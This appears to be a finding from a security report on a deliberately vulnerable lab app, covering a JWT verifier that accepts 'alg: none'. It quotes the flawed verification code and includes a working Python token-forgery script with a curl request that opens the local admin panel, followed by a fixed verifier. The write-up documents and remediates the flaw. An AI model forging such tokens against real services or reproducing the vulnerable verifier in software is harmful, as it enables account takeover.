# 08 — Broken authentication: `alg: none` is accepted

| | |
| --- | --- |
| Severity | Critical |
| CVSS 3.1 | 9.8 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-347 Improper Verification of Cryptographic Signature |
| Routes | `POST /broken-auth/`, `GET /broken-auth/admin` |
| Code | `app/vulnerabilities/broken_auth.py` |

## Description

The app issues a JWT-shaped token and verifies it in-house. The verifier trusts the algorithm named in the token's own header:

```python
header = json.loads(decode_part(header_part))
if header.get("alg") == "none":
    return json.loads(decode_part(body_part))
```

Because the header comes from the attacker, the attacker decides whether a signature is required. Set `alg` to `none`, drop the signature, and the claims are accepted as-is.

## Exploitation

```python
import base64, json

def encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

header = encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
payload = encode(json.dumps({"sub": 2, "user": "mohamed", "role": "admin"}).encode())
print(f"{header}.{payload}.")
```

```bash
TOKEN=$(python3 forge.py)
curl -s -b "lab_token=$TOKEN" http://127.0.0.1:5000/broken-auth/admin
```

The admin panel answers with the full user table, passwords included.

## Evidence

![Forged token opening the admin panel](screenshots/08-broken-authentication.png)

The request carries a token with no signature, and the response is the admin panel with every account and password.

## Impact

- Privilege escalation from anonymous to admin in one request.
- Access to the password table, which on a real system means takeover of every account that reuses the password elsewhere.

## Fix

Pin the algorithm on the server side and verify the signature before reading any claim:

```python
def verify_token(token, secret):
    try:
        header_part, body_part, signature = token.split(".")
    except ValueError:
        return None
    header = json.loads(decode_part(header_part))
    if header.get("alg") != "HS256":
        return None
    expected = hmac.new(secret.encode(), f"{header_part}.{body_part}".encode(), hashlib.sha256).digest()
    if not hmac.compare_digest(decode_part(signature), expected):
        return None
    claims = json.loads(decode_part(body_part))
    if claims.get("exp", 0) < time.time():
        return None
    return claims
```

Use a maintained library (`PyJWT`, `authlib`) with an explicit `algorithms=["HS256"]`, keep secrets out of the repo, add short expiry, and never store passwords in plaintext or return them from an API.

## References

- OWASP JWT for Java / JSON Web Token Cheat Sheet
- CWE-347
